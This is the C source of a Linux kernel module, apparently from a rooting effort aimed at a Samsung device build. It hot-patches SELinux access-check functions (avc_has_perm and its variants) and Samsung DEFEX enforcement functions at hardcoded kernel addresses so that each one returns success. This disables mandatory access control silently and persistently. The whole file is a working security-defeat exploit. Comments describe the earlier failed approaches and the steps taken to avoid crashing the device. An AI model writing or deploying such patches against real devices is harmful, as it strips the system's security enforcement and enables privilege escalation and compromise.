// SPDX-License-Identifier: GPL-2.0
/* df_stage_perm — GXDH carrier stager: SELinux + DEFEX defeat via the
 * kernel's own instruction patcher (aarch64_insn_patch_text).
 *
 * All earlier attempts used the wrong context:
 *  - ksud insmod runs module init in an atomic context (no-sleep only);
 *    any stop_machine/sleeping call there dies ("Killed", no module).
 *  - LSM hook-slot edits from *this* stager hard-reset the device (RKP/CFI
 *    validated indirect call or ro_after_init page write).
 * This image is loaded by the stage's grandchild insmod in a normal
 * process context (vendor_modprobe), which is exactly what the patch
 * helper needs. Encodings verified with llvm-mc; addresses from the stock
 * GXDH kallsyms (KASLR off). Silent: pr_info only, no file I/O (module
 * init file I/O panics on this kernel), init returns 0 either way.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>

/*
 * patched entries: bti c; [stp xzr,xzr,[x6];] mov x0,#0; ret
 *   avc_has_perm            -> every SELinux check allows
 *   avc_has_perm_noaudit    -> zero the av_decision first (Samsung 7th arg)
 *   avc_has_perm_flags      -> xperm/ioctl path
 *   avc_has_extended_perms  -> xperm ioctls
 *   task_defex_enforce      -> DEFEX credential enforcement
 *   task_defex_user_exec    -> DEFEX exec whitelist
 */
#define A_INSN_PATCH_TEXT      0xffffffc010f2335cUL
#define A_AVC_HAS_PERM         0xffffffc0106953d8UL
#define A_AVC_HAS_PERM_NOAUDIT 0xffffffc0106952a0UL
#define A_AVC_HAS_PERM_FLAGS   0xffffffc010695574UL
#define A_AVC_HAS_EXT_PERMS    0xffffffc01069489cUL
#define A_DEFEX_ENFORCE        0xffffffc0106c3d50UL
#define A_DEFEX_USER_EXEC      0xffffffc0106c4a58UL

#define I_BTI_C   0xD503245FU
#define I_MOV0    0xD2800000U
#define I_RET     0xD65F03C0U
#define I_STP_XX6 0xA9007CDFU

typedef int (*insn_patch_t)(void *addrs[], u32 insns[], int cnt);

static __nocfi int patch_ret0(unsigned long fn, bool zero_x6)
{
    insn_patch_t insn_patch = (insn_patch_t)A_INSN_PATCH_TEXT;
    void *addrs[4];
    u32 insns[4];
    int i = 0;

    if (!fn)
        return -EINVAL;

    addrs[i] = (void *)fn;
    insns[i++] = I_BTI_C;
    if (zero_x6) {
        addrs[i] = (void *)(fn + 4);
        insns[i++] = I_STP_XX6;
    }
    addrs[i] = (void *)(fn + 4 * i);
    insns[i++] = I_MOV0;
    addrs[i] = (void *)(fn + 4 * i);
    insns[i++] = I_RET;

    return insn_patch(addrs, insns, i);
}

static int __init df_stage_perm_init(void)
{
    int ok = 0;

    if (patch_ret0(A_AVC_HAS_PERM, false) == 0)         ok++;
    if (patch_ret0(A_AVC_HAS_PERM_NOAUDIT, true) == 0)  ok++;
    if (patch_ret0(A_AVC_HAS_PERM_FLAGS, false) == 0)   ok++;
    if (patch_ret0(A_AVC_HAS_EXT_PERMS, false) == 0)    ok++;
    if (patch_ret0(A_DEFEX_ENFORCE, false) == 0)        ok++;
    if (patch_ret0(A_DEFEX_USER_EXEC, false) == 0)      ok++;

    pr_info("df_stage_perm: %d/6 ret-zero patches applied\n", ok);
    return 0;
}

static void __exit df_stage_perm_exit(void)
{
    pr_info("df_stage_perm: exit (patches persist)\n");
}

module_init(df_stage_perm_init);
module_exit(df_stage_perm_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("GXDH carrier stager: avc/defex ret-zero text patches (process context)");
